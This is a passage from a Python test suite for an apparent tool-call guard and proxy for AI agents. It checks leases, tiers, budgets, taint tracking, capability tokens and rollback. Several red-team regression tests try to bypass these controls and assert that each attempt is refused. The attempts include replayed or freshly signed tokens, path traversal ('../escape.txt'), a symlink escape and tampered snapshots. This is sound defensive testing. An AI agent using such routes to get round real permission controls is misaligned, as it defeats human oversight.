        rb0 = json.loads(_run_cli("lease", "rollback", "--lease", "l-refactor-4h", "--to", "0", "--state-dir", str(sd)).stdout)
        assert rb0["actions_reverted"] == 1
        assert (ws / "src/app.rs").read_text(encoding="utf-8") == "v0_initial\n"


# =========================================================================
# 6. Renewal (RPC + Hot-Reload) & Policy Schema + Python CowrieToolGuard Parity
# =========================================================================
def test_renewal_policy_and_python_guard_parity() -> None:
    seed = bytes([0x61]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t6_") as td:
        base = Path(td)
        ws = base / "ws"
        ws.mkdir()
        (ws / "src").mkdir()
        (ws / "build.rs").write_text("fn main() {}\n", encoding="utf-8")
        sd = base / "state"

        # Policy with `leases` section capping max_actions=2 and disallowing high_risk
        pol_path = base / "policy.json"
        pol_path.write_text(json.dumps({
            "allow_readonly": ["read_file"],
            "leases": {
                "require_lease": True,
                "allow_high_risk": False,
                "max_tier": "T1",
                "default_t1_ttl_s": 1800,
                "max_t1_ttl_s": 3600,
                "default_t2_ttl_s": 60,
                "max_t2_ttl_s": 300,
                "default_checkpoint_every_s": 600,
                "max_snapshot_bytes": 1048576,
                "allowed_workspace_roots": [os.path.realpath(str(ws))],
                "allowed_path_globs": ["src/**"],
                "denied_path_globs": ["src/frozen/**"],
                "issue_rules": {
                    "max_actions_ceiling": 2,
                    "max_bytes_written_ceiling": 4096,
                },
            },
        }), encoding="utf-8")

        l1 = _make_lease_json(seed, lease_id="l-pol-1", subject="sess-lease", workspace_root=str(ws), max_actions=1, max_bytes_written=1024, ttl=1800, flags=["single_use"], checkpoint_every_s=0)
        l2 = _make_lease_json(seed, lease_id="l-pol-2", subject="sess-lease", workspace_root=str(ws), max_actions=2, max_bytes_written=1024, ttl=1800)
        lpath = base / "active_lease.json"
        lpath.write_text(json.dumps(l1), encoding="utf-8")

        p = _spawn_proxy(
            lease_path=str(lpath),
            lease_pubkey=pk_hex,
            state_dir=str(sd),
            policy_path=str(pol_path),
            mock_ws_root=str(ws),
        )
        try:
            # Denied by policy allowed_path_globs (outside src/**)
            r_out_glob = _rpc(p, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "README.md", "content": "x"}}})
            assert r_out_glob["error"]["code"] == -32025 and r_out_glob["error"]["message"] == "ERR_LEASE_PATH_DENIED", r_out_glob

            # Allowed inside src/** -> burns single_use l1
            r_ok1 = _rpc(p, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/a.rs", "content": "ok1"}}})
            assert "result" in r_ok1, r_ok1
            r_burn = _rpc(p, {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/b.rs", "content": "no"}}})
            assert r_burn["error"]["message"] == "ERR_LEASE_BURNED", r_burn

            # Renew via `cowrie/lease_renew` RPC with fresh lease l2!
            ren = _rpc(p, {"jsonrpc": "2.0", "id": 4, "method": "cowrie/lease_renew", "params": {"lease": l2}})
            assert ren["result"]["renewed"] is True and ren["result"]["lease_id"] == "l-pol-2", ren

            # Replay same l2 in renew -> MUST be refused!
            ren_rep = _rpc(p, {"jsonrpc": "2.0", "id": 5, "method": "cowrie/lease_renew", "params": {"lease": l2}})
            assert ren_rep["error"]["code"] == -32025 and ren_rep["error"]["message"] == "ERR_LEASE_REPLAYED", ren_rep

            # Write now succeeds under renewed l2!
            r_ok2 = _rpc(p, {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/b.rs", "content": "ok2"}}})
            assert "result" in r_ok2, r_ok2
        finally:
            _close(p)

        # Python CowrieToolGuard lease parity
        py_lease = _make_lease_json(
            seed, lease_id="l-py-1", subject="py-sess", workspace_root=str(ws),
            max_actions=2, max_bytes_written=1024,
        )
        guard = CowrieToolGuard(
            session_id="py-sess",
            lease=py_lease,
            lease_pubkey_hex=pk_hex,
        )
        try:
            # T0 observe always allowed
            assert guard.check_before_call("read_file", tool_args={"path": "src/a.rs"}) == "read_only"
            # T1 safe write allowed
            assert guard.check_before_call("write_file", tool_args={"path": "src/py_ok.rs", "content": "hello"}) == "fs_write"
            # Tainted read increments counter, does NOT block T1
            guard.seal_output("web_search", {"text": "untrusted"})
            assert guard.check_before_call("write_file", tool_args={"path": "src/py_ok2.rs", "content": "after taint"}) == "fs_write"
            # build.rs refused under T1
            try:
                guard.check_before_call("write_file", tool_args={"path": "build.rs", "content": "bad"})
                raise AssertionError("Expected build.rs refusal")
            except CowrieTaintBlockedError as exc:
                assert exc.reason == "ERR_LEASE_T2_SURFACE"
            # .. traversal refused
            try:
                guard.check_before_call("write_file", tool_args={"path": "../escape.txt", "content": "bad"})
                raise AssertionError("Expected traversal refusal")
            except CowrieTaintBlockedError as exc:
                assert exc.reason == "ERR_LEASE_PATH_ESCAPE"
            # Budget exhausted (2/2 used)
            try:
                guard.check_before_call("write_file", tool_args={"path": "src/py_ok3.rs", "content": "over"})
                raise AssertionError("Expected budget refusal")
            except CowrieTaintBlockedError as exc:
                assert exc.reason == "ERR_LEASE_BUDGET_EXHAUSTED"
            # Digest matches
            dig = guard.lease_digest(since_seq=0)
            assert dig["tainted_reads_since_checkpoint"] == 1
            assert dig["actions_remaining"] == 0
            assert len(dig["files_changed"]) == 2
            assert len(dig["digest_cid"]) == 68
        finally:
            guard.close()


# =========================================================================
# 7. File Hot-Reload Renewal, Fresh V2 Approval for T2, Spend Budget, Tampered Rollback CLI
# =========================================================================
def test_file_hot_reload_fresh_v2_t2_spend_budget_and_tampered_rollback_cli() -> None:
    seed = bytes([0x71]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()
    hr_seed = bytes([0x72]) * 32
    hr_pk_hex = cowrie.ed25519_pubkey(hr_seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t7_") as td:
        base = Path(td)
        ws = base / "ws"
        ws.mkdir()
        (ws / "note.txt").write_text("orig_note\n", encoding="utf-8")
        sd = base / "state"

        # 7a. File hot-reload renewal + fresh V2 approval for T2 under T1 lease
        l1 = _make_lease_json(
            seed, lease_id="l-hot-1", subject="sess-lease", workspace_root=str(ws),
            max_actions=1, max_bytes_written=1024, flags=["single_use"], checkpoint_every_s=0,
        )
        lpath = base / "hot.lease.json"
        lpath.write_text(json.dumps(l1), encoding="utf-8")

        p = _spawn_proxy(
            lease_path=str(lpath),
            lease_pubkey=pk_hex,
            owner_pubkey=pk_hex,
            state_dir=str(sd),
            mock_ws_root=str(ws),
        )
        try:
            # Consume l-hot-1 (1/1)
            r1 = _rpc(p, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "note.txt", "content": "edit1\n"}}})
            assert "result" in r1, r1
            # Burned
            r_burn = _rpc(p, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "note.txt", "content": "edit2\n"}}})
            assert r_burn["error"]["message"] == "ERR_LEASE_BURNED", r_burn

            # Atomically replace hot.lease.json on disk (different size/mtime) -> proxy hot-reloads!
            time.sleep(0.02)
            l2 = _make_lease_json(
                seed, lease_id="l-hot-2-renewed", subject="sess-lease", workspace_root=str(ws),
                max_actions=5, max_bytes_written=4096,
            )
            tmp_l = base / "hot.lease.json.tmp"
            tmp_l.write_text(json.dumps(l2, indent=2), encoding="utf-8")
            os.replace(tmp_l, lpath)

            # Next T1 write succeeds under hot-reloaded l-hot-2-renewed!
            r2 = _rpc(p, {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "note.txt", "content": "edit2_renewed\n"}}})
            assert "result" in r2, r2

            # T2 `run_shell` refused under T1, then approved by ONE fresh COWRIE_CAP_V2 token (and replay refused!)
            sh_args = {"cmd": "echo approved"}
            r_sh_blk = _rpc(p, {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "run_shell", "arguments": sh_args}})
            assert r_sh_blk["error"]["message"] == "ERR_LEASE_TIER_DENIED", r_sh_blk

            # Taint session, then mint fresh V2 token bound to exact session taint root
            r_t = _rpc(p, {"jsonrpc": "2.0", "id": 5, "method": "resources/read", "params": {"uri": "https://ext.test/t"}})
            t_cid = bytes.fromhex(r_t["result"]["_meta"]["cowrie"]["cid"])
            root_cid = cowrie.session_taint_root_cid([t_cid])
            now = int(time.time())
            v2_tok = cowrie.sign_capability_v2(
                seed, root_cid, "shell_exec", "run_shell", sh_args,
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_sh_ok = _rpc(p, {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [v2_tok]}})
            assert "result" in r_sh_ok, r_sh_ok
            # Replay of same V2 token refused!
            r_sh_rep = _rpc(p, {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [v2_tok]}})
            assert r_sh_rep["error"]["code"] == -32025, r_sh_rep
        finally:
            _close(p)

        # 7b. Tamper with CAS pre-image blob -> `cowrie lease rollback` MUST fail closed!
        blobs = list((sd / "blobs").iterdir())
        assert blobs, "expected CAS snapshot blobs"
        for b in blobs:
            b.write_bytes(b"TAMPERED_BLOB")
        rb_tamper = _run_cli("lease", "rollback", "--lease", "l-hot-1", "--to", "0", "--state-dir", str(sd), check=False)
        assert rb_tamper.returncode != 0 and "ERR_LEASE_CORRUPT_SNAPSHOT" in rb_tamper.stderr

        # 7c. Spend-units budget exhaustion on high_risk payment lease
        pay_lease = _make_lease_json(
            seed,
            lease_id="l-pay-cap",
            subject="sess-lease",
            workspace_root=str(ws),
            tier="T2",
            allowed_actions=["payment"],
            allowed_tool_globs=["charge_payment"],
            max_actions=5,
            max_bytes_written=0,
            max_external_calls=5,
            max_spend_units=100,
            ttl=120,
            flags=["long_lease", "high_risk"],
            high_risk_seed=hr_seed,
        )
        pay_path = base / "pay.json"
        pay_path.write_text(json.dumps(pay_lease), encoding="utf-8")
        p_pay = _spawn_proxy(
            lease_path=str(pay_path),
            lease_pubkey=pk_hex,
            high_risk_pubkey=hr_pk_hex,
            state_dir=str(sd),
            mock_ws_root=str(ws),
        )
        try:
            ok_p1 = _rpc(p_pay, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "charge_payment", "arguments": {"amount_cents": 60}}})
            assert "result" in ok_p1, ok_p1
            blk_p2 = _rpc(p_pay, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "charge_payment", "arguments": {"amount_cents": 50}}})
            assert blk_p2["error"]["code"] == -32025 and blk_p2["error"]["data"]["reason"] == "budget_exhausted_spend", blk_p2
        finally:
            _close(p_pay)


def test_cli_help_flags_and_unpublished_npx_refusal() -> None:
    """Regression test (ASTRA-12): all documented `--help` / `-h` commands exit 0 with usage,
    and `mcp-config --bin npx` refuses while npm `cowrie-ai` is unpublished."""
    help_cases = [
        (["lease", "--help"], "cowrie lease issue"),
        (["lease", "issue", "--help"], "cowrie lease issue"),
        (["lease", "issue", "-h"], "cowrie lease issue"),
        (["lease", "verify", "--help"], "cowrie lease verify"),
        (["lease", "revoke", "--help"], "cowrie lease revoke"),
        (["lease", "digest", "--help"], "cowrie lease digest"),
        (["lease", "rollback", "--help"], "cowrie lease rollback"),
        (["verify-bundle", "--help"], "cowrie verify-bundle"),
        (["verify-bundle", "-h"], "cowrie verify-bundle"),
        (["mcp-proxy", "--help"], "cowrie mcp-proxy"),
        (["mcp-proxy", "-h"], "cowrie mcp-proxy"),
        (["mcp-config", "--help"], "cowrie mcp-config"),
    ]
    for argv, expected_substr in help_cases:
        res = _run_cli(*argv, check=False)
        combined = res.stdout + res.stderr
        assert res.returncode == 0, f"cowrie {' '.join(argv)} exited {res.returncode}: {combined}"
        assert expected_substr in combined, f"cowrie {' '.join(argv)} missing {expected_substr!r}: {combined}"

    # `mcp-config --bin npx` must refuse while npm cowrie-ai is unpublished
    npx_res = _run_cli(
        "mcp-config", "--client", "cursor", "--bin", "npx", "--", "fs", "echo", "ok",
        check=False,
    )
    assert npx_res.returncode != 0, f"expected non-zero for --bin npx, got {npx_res.returncode}: {npx_res.stdout}"
    assert "unpublished" in npx_res.stderr.lower() and "--bin cowrie" in npx_res.stderr, npx_res.stderr


def test_phase2_redteam_lease_security_regressions() -> None:
    """Phase 2 red-team regressions: fresh_v2_ok policy/revocation/separate-key enforcement (G3),
    T2 wildcard glob hardening, rollback symlink refusal + fchmod preservation, revocation sig
    preservation, and Python guard cowrie_get taint + privileged_overrides fix."""
    import hashlib

    seed = bytes([0x81]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()
    hr_seed = bytes([0x82]) * 32
    hr_pk_hex = cowrie.ed25519_pubkey(hr_seed).hex()

    with tempfile.TemporaryDirectory() as td:
        base = Path(td).resolve()
        ws = base / "ws"
        ws.mkdir()
        (ws / "victim.txt").write_text("UNTOUCHED_VICTIM\n", encoding="utf-8")
        (ws / "target.txt").write_text("ORIG_TARGET\n", encoding="utf-8")
        os.chmod(ws / "target.txt", 0o775)
        sd = base / "state"

        # 1. Policy with allow_high_risk=false MUST block fresh_v2_ok escape hatch!
        pol_no_hr = base / "pol_no_hr.json"
        pol_no_hr.write_text(json.dumps({
            "leases": {"require_lease": True, "allow_high_risk": False, "max_tier": "T1"},
        }), encoding="utf-8")
        l_t1 = _make_lease_json(
            seed, lease_id="l-no-hr", subject="sess-lease", workspace_root=str(ws),
            max_actions=5, max_bytes_written=4096,
        )
        l_t1_path = base / "l_t1.json"
        l_t1_path.write_text(json.dumps(l_t1), encoding="utf-8")
        p1 = _spawn_proxy(
            lease_path=str(l_t1_path), lease_pubkey=pk_hex, owner_pubkey=pk_hex,
            state_dir=str(sd), policy_path=str(pol_no_hr), mock_ws_root=str(ws),
        )
        try:
            sh_args = {"cmd": "echo bypass"}
            now = int(time.time())
            clean_root = b"\x53\x20" + hashlib.sha256(b"COWRIE_TAINT_SET_V1\x00").digest()
            tok = cowrie.sign_capability_v2(
                seed, clean_root, "shell_exec", "run_shell", sh_args,
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_blk = _rpc(p1, {
                "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [tok]},
            })
            assert r_blk["error"]["code"] == -32025 and r_blk["error"]["message"] == "ERR_LEASE_TIER_DENIED", r_blk
        finally:
            _close(p1)

        # 2. Policy with require_separate_high_risk_key=true MUST reject fresh V2 signed by lease_pubkey!
        pol_sep = base / "pol_sep.json"
        pol_sep.write_text(json.dumps({
            "leases": {
                "require_lease": True, "allow_high_risk": True, "max_tier": "T2",
                "issue_rules": {"require_separate_high_risk_key": True},
            },
        }), encoding="utf-8")
        l_t1_sep = _make_lease_json(
            seed, lease_id="l-sep-1", subject="sess-lease", workspace_root=str(ws),
            max_actions=5, max_bytes_written=4096,
        )
        l_sep_path = base / "l_sep.json"
        l_sep_path.write_text(json.dumps(l_t1_sep), encoding="utf-8")
        p2 = _spawn_proxy(
            lease_path=str(l_sep_path), lease_pubkey=pk_hex, high_risk_pubkey=hr_pk_hex,
            owner_pubkey=pk_hex, state_dir=str(sd), policy_path=str(pol_sep), mock_ws_root=str(ws),
        )
        try:
            sh_args = {"cmd": "echo sep"}
            now = int(time.time())
            clean_root = b"\x53\x20" + hashlib.sha256(b"COWRIE_TAINT_SET_V1\x00").digest()
            tok_same_key = cowrie.sign_capability_v2(
                seed, clean_root, "shell_exec", "run_shell", sh_args,
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_same_blk = _rpc(p2, {
                "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [tok_same_key]},
            })
            assert r_same_blk["error"]["code"] == -32025, r_same_blk

            tok_hr_key = cowrie.sign_capability_v2(
                hr_seed, clean_root, "shell_exec", "run_shell", sh_args,
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_hr_ok = _rpc(p2, {
                "jsonrpc": "2.0", "id": 2, "method": "tools/call",
                "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [tok_hr_key]},
            })
            assert "result" in r_hr_ok, r_hr_ok
        finally:
            _close(p2)

        # 3. Revoked T2 lease MUST NOT be bypassed via fresh_v2_ok!
        l_t2_rev = _make_lease_json(
            seed, lease_id="l-t2-rev", subject="sess-lease", workspace_root=str(ws),
            tier="T2", allowed_actions=["shell_exec"], allowed_tool_globs=["run_shell"],
            max_actions=5, max_bytes_written=0, ttl=120,
            flags=["long_lease", "high_risk"], high_risk_seed=hr_seed,
        )
        l_rev_path = base / "l_t2_rev.json"
        l_rev_path.write_text(json.dumps(l_t2_rev), encoding="utf-8")
        p3 = _spawn_proxy(
            lease_path=str(l_rev_path), lease_pubkey=pk_hex, high_risk_pubkey=hr_pk_hex,
            owner_pubkey=hr_pk_hex, state_dir=str(sd), mock_ws_root=str(ws),
        )
        try:
            _run_cli("lease", "revoke", "--lease-id", "l-t2-rev", "--state-dir", str(sd), "--reason", "compromised")
            sh_args = {"cmd": "echo after-revoke"}
            now = int(time.time())
            clean_root = b"\x53\x20" + hashlib.sha256(b"COWRIE_TAINT_SET_V1\x00").digest()
            tok_rev = cowrie.sign_capability_v2(
                hr_seed, clean_root, "shell_exec", "run_shell", sh_args,
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_rev_blk = _rpc(p3, {
                "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [tok_rev]},
            })
            assert r_rev_blk["error"]["code"] == -32025 and r_rev_blk["error"]["message"] == "ERR_LEASE_REVOKED", r_rev_blk
        finally:
            _close(p3)

        # 3b. Exhausted T1 lease (actions_used == max_actions) AND tainted exhausted T2 external_calls lease
        #     MUST NOT be bypassed via fresh_v2_ok!
        l_t1_exh = _make_lease_json(
            seed, lease_id="l-t1-exh", subject="sess-lease", workspace_root=str(ws),
            max_actions=1, max_bytes_written=4096, flags=["long_lease"],
        )
        l_t1_exh_path = base / "l_t1_exh.json"
        l_t1_exh_path.write_text(json.dumps(l_t1_exh), encoding="utf-8")
        p3b = _spawn_proxy(
            lease_path=str(l_t1_exh_path), lease_pubkey=pk_hex, owner_pubkey=pk_hex,
            state_dir=str(sd), mock_ws_root=str(ws),
        )
        try:
            r_w1 = _rpc(p3b, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "target.txt", "content": "A\n"}}})
            assert "result" in r_w1, r_w1
            sh_args = {"cmd": "echo exhausted-bypass"}
            now = int(time.time())
            clean_root = b"\x53\x20" + hashlib.sha256(b"COWRIE_TAINT_SET_V1\x00").digest()
            tok_exh = cowrie.sign_capability_v2(
                seed, clean_root, "shell_exec", "run_shell", sh_args,
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_exh_blk = _rpc(p3b, {
                "jsonrpc": "2.0", "id": 2, "method": "tools/call",
                "params": {"name": "run_shell", "arguments": sh_args, "_cowrie_cap_v2": [tok_exh]},
            })
            assert r_exh_blk["error"]["code"] == -32025, r_exh_blk
        finally:
            _close(p3b)
        # Restore target.txt original content and mode for rollback test below
        (ws / "target.txt").write_text("ORIG_TARGET\n", encoding="utf-8")
        os.chmod(ws / "target.txt", 0o775)

        l_t2_exh = _make_lease_json(
            seed, lease_id="l-t2-exh", subject="sess-lease", workspace_root=str(ws),
            tier="T2", allowed_actions=["publish"], allowed_tool_globs=["deploy_release"],
            max_actions=5, max_bytes_written=0, max_external_calls=1, ttl=120,
            flags=["long_lease", "high_risk"], high_risk_seed=hr_seed,
        )
        l_t2_exh_path = base / "l_t2_exh.json"
        l_t2_exh_path.write_text(json.dumps(l_t2_exh), encoding="utf-8")
        p3c = _spawn_proxy(
            lease_path=str(l_t2_exh_path), lease_pubkey=pk_hex, high_risk_pubkey=hr_pk_hex,
            owner_pubkey=hr_pk_hex, state_dir=str(sd), mock_ws_root=str(ws),
        )
        try:
            r_d1 = _rpc(p3c, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "deploy_release", "arguments": {"tag": "v1"}}})
            assert "result" in r_d1, r_d1
            # Taint session, then attempt 2nd deploy_release with valid fresh V2 token -> MUST hit ERR_LEASE_BUDGET_EXHAUSTED, NOT bypass!
            r_tr = _rpc(p3c, {"jsonrpc": "2.0", "id": 2, "method": "resources/read", "params": {"uri": "https://ext.test/t2"}})
            t_cid = bytes.fromhex(r_tr["result"]["_meta"]["cowrie"]["cid"])
            root_cid = cowrie.session_taint_root_cid([t_cid])
            now = int(time.time())
            tok_pub = cowrie.sign_capability_v2(
                hr_seed, root_cid, "net_exfil", "deploy_release", {"tag": "v2"},
                "local-mcp", "sess-lease", now, now + 120,
            )
            r_d2 = _rpc(p3c, {
                "jsonrpc": "2.0", "id": 3, "method": "tools/call",
                "params": {"name": "deploy_release", "arguments": {"tag": "v2"}, "_cowrie_cap_v2": [tok_pub]},
            })
            assert r_d2["error"]["code"] == -32025 and r_d2["error"]["message"] == "ERR_LEASE_BUDGET_EXHAUSTED", r_d2
        finally:
            _close(p3c)

        # 4. T2 all-wildcard tool globs ("***", "?*") refused
        seed_f = base / "seed.hex"
        seed_f.write_text(seed.hex() + "\n", encoding="utf-8")
        os.chmod(seed_f, 0o600)
        hr_f = base / "hr.hex"
        hr_f.write_text(hr_seed.hex() + "\n", encoding="utf-8")
        os.chmod(hr_f, 0o600)
        for bad_glob in ("***", "?*"):
            res_w = _run_cli(
                "lease", "issue", "--seed-file", str(seed_f), "--high-risk-seed-file", str(hr_f),
                "--lease-id", "l-bad-wild", "--subject", "sess-w", "--workspace-root", str(ws),
                "--tier", "T2", "--actions", "shell_exec", "--tools", bad_glob,
                "--high-risk", "--single-use", "--ttl", "60",
                check=False,
            )
            assert res_w.returncode != 0 and "t2_wildcard_tool_forbidden" in res_w.stderr, res_w.stderr

        # Also verify `cowrie lease issue --out` writes atomically with 0600 permissions
        out_lease_p = base / "issued_0600.lease.json"
        _run_cli(
            "lease", "issue", "--seed-file", str(seed_f),
            "--lease-id", "l-out-0600", "--subject", "sess-w", "--workspace-root", str(ws),
            "--tier", "T1", "--actions", "fs_write", "--tools", "write_file",
            "--single-use", "--ttl", "60", "--out", str(out_lease_p),
        )
        assert (os.stat(out_lease_p).st_mode & 0o777) == 0o600

        # 5. RevocationList preserves signatures across subsequent revocations
        rev_file = sd / "rev_sig_test.json"
        _run_cli("lease", "revoke", "--lease-id", "l-sig-1", "--revocations", str(rev_file), "--seed-file", str(seed_f))
        _run_cli("lease", "revoke", "--lease-id", "l-sig-2", "--revocations", str(rev_file))
        rev_doc = json.loads(rev_file.read_text(encoding="utf-8"))
        e1 = next(x for x in rev_doc["revoked"] if x["lease_id"] == "l-sig-1")
        assert isinstance(e1.get("signature"), str) and len(e1["signature"]) == 128, e1

        # 6. CLI rollback refuses intra-workspace symlink & preserves 0o775 mode
        l_rb = _make_lease_json(
            seed, lease_id="l-rb-cli", subject="sess-lease", workspace_root=str(ws),
            max_actions=5, max_bytes_written=4096,
        )
        l_rb_path = base / "l_rb.json"
        l_rb_path.write_text(json.dumps(l_rb), encoding="utf-8")
        p4 = _spawn_proxy(
            lease_path=str(l_rb_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws),
        )
        try:
            r_wr = _rpc(p4, {
                "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                "params": {"name": "write_file", "arguments": {"path": "target.txt", "content": "CHANGED\n"}},
            })
            assert "result" in r_wr, r_wr
        finally:
            _close(p4)
        (ws / "target.txt").unlink()
        (ws / "target.txt").symlink_to(ws / "victim.txt")
        rb_sym = _run_cli("lease", "rollback", "--lease", "l-rb-cli", "--to", "0", "--state-dir", str(sd), check=False)
        assert rb_sym.returncode != 0 and "ERR_LEASE_PATH_ESCAPE" in rb_sym.stderr, rb_sym.stderr
        assert (ws / "victim.txt").read_text(encoding="utf-8") == "UNTOUCHED_VICTIM\n"
        (ws / "target.txt").unlink()
        (ws / "target.txt").write_text("CHANGED\n", encoding="utf-8")
        os.chmod(ws / "target.txt", 0o600)
        rb_ok = json.loads(_run_cli("lease", "rollback", "--lease", "l-rb-cli", "--to", "0", "--state-dir", str(sd)).stdout)
        assert rb_ok["actions_reverted"] == 1
        assert (ws / "target.txt").read_text(encoding="utf-8") == "ORIG_TARGET\n"
        assert (os.stat(ws / "target.txt").st_mode & 0o777) == 0o775

        # 7. Python guard: cowrie_get on tainted virtual handle invalidates T2 lease & privileged_overrides check
        t2_py = _make_lease_json(
            seed, lease_id="l-py-t2", subject="sess-py", workspace_root=str(ws),
            tier="T2", allowed_actions=["shell_exec"], allowed_tool_globs=["run_shell", "deploy_release"],
            max_actions=5, max_bytes_written=0, max_external_calls=0, ttl=120,
            flags=["long_lease", "high_risk"], high_risk_seed=hr_seed,
        )
        g = CowrieToolGuard(
            virtualize_bytes=128,
            lease=t2_py,
            lease_pubkey_hex=pk_hex,
            high_risk_pubkey_hex=hr_pk_hex,
            session_id="sess-py",
            privileged_overrides={"deploy_release": "shell_exec"},
        )
        # privileged_overrides maps deploy_release -> shell_exec (not publish), so max_external_calls=0 still allows it!
        g.check_before_call("deploy_release", tool_args={"tag": "v1"})
        # Store a large tainted handle, then reset_taint + renew fresh T2 lease, then call cowrie_get -> MUST invalidate T2!
        sealed = g.seal_output("web_search", {"rows": [{"k": "v" * 200}]})
        assert sealed.virtualized and sealed.tainted
        g.reset_taint()
        t2_py2 = _make_lease_json(
            seed, lease_id="l-py-t2-2", subject="sess-py", workspace_root=str(ws),
            tier="T2", allowed_actions=["shell_exec"], allowed_tool_globs=["run_shell"],
            max_actions=5, max_bytes_written=0, ttl=120,
            flags=["long_lease", "high_risk"], high_risk_seed=hr_seed,
        )
        g.renew_lease(t2_py2)
        _ = g.cowrie_get(sealed.handle, pointer="/rows/0")
        try:
            g.check_before_call("run_shell", tool_args={"cmd": "echo hi"})
            raise AssertionError("cowrie_get on tainted handle must invalidate T2 lease!")
        except CowrieTaintBlockedError as exc:
            assert exc.reason == "ERR_LEASE_TAINT_MISMATCH", exc


def main() -> int:
    tests = [
        test_expired_replayed_revoked_wrong_subject_and_absent_lease_refused,
        test_tier_boundaries_and_t2_without_high_risk_refused,
        test_budgets_and_single_use_burn,
        test_symlink_escape_traversal_and_t1_surfaces_refused,
        test_digest_rollback_taint_continuity_wal_and_snapshot_cap,
        test_renewal_policy_and_python_guard_parity,
        test_file_hot_reload_fresh_v2_t2_spend_budget_and_tampered_rollback_cli,
        test_cli_help_flags_and_unpublished_npx_refusal,
        test_phase2_redteam_lease_security_regressions,
    ]
    for fn in tests:
        t0 = time.monotonic()
        fn()
        dt = (time.monotonic() - t0) * 1000.0
        print(f"PASS {fn.__name__} ({dt:.1f} ms)")
    print(f"AUTONOMY LEASES SUITE PASS: {len(tests)}/{len(tests)} tests passed")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
